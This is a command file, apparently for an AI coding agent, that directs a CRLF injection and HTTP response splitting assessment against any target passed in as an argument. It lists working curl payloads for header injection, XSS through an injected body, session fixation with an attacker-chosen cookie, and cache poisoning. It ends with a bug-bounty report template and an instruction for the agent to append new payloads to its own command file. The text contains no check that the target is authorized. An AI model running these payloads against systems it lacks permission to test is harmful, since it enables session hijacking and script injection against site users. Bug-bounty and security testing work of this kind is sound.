# CRLF — CRLF Injection / HTTP Response Splitting

Target: $ARGUMENTS

Execute a full CRLF injection assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "crlf"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find parameters that appear in response headers:
- Redirect parameters: ?url=, ?redirect=, ?next=, ?return=
- Parameters reflected in Set-Cookie header
- Parameters reflected in Location header
- Custom header injection points

---

## Phase 3 — Attack

### Payload Set A — Basic CRLF
```bash
curl -s -I "https://target.com/?next=%0d%0aSet-Cookie:injected=value" | grep -i "injected\|set-cookie"
curl -s -I "https://target.com/?url=%0d%0aSet-Cookie:injected=value" | grep -i "injected\|set-cookie"
curl -s -I "https://target.com/?redirect=%0d%0aX-Injected:yes" | grep -i "injected"
```

### Payload Set B — Double Encoded
```bash
curl -s -I "https://target.com/?next=%250d%250aSet-Cookie:injected=1" | grep -i "injected"
curl -s -I "https://target.com/?next=%0aSet-Cookie:injected=1" | grep -i "injected"
```

### Payload Set C — XSS via CRLF (Header Injection → XSS)
Inject a new Content-Type header or body:
```bash
curl -s "https://target.com/?next=%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(document.domain)</script>"
```

### Payload Set D — Session Fixation via CRLF
```bash
curl -s -I "https://target.com/?redirect=%0d%0aSet-Cookie:session=ATTACKER_SESSION;Path=/" | grep -i "set-cookie"
```

### Payload Set E — Cache Poisoning via CRLF
```bash
curl -s -I "https://target.com/?url=%0d%0aX-Cache-Status:HIT%0d%0aX-Injected:yes"
```

---

## Phase 4 — Confirm

Confirmed if:
- Injected header appears in response (Set-Cookie, X-Custom, Location)
- Response body split — injected content appears in body

---

## Phase 5 — Report

No confirmed findings: print "No confirmed CRLF on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# CRLF Injection — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Parameter, what was injected, impact}

## Vulnerable Endpoint
{Full URL with payload}

## Proof of Concept

### URL
```
{full URL with CRLF payload}
```

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{response headers showing injected header}
```

## Impact
{Concrete — session fixation / XSS / cache poisoning / phishing via header injection}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Encode or strip CRLF characters (%0d, %0a) from all user input before using in HTTP response headers. Use framework-provided header setting methods.
```

---

## Phase 6 — Self-Update

Append new confirmed CRLF payloads to C:\Users\Harikrishna_Valugond\.claude\commands\crlf.md.
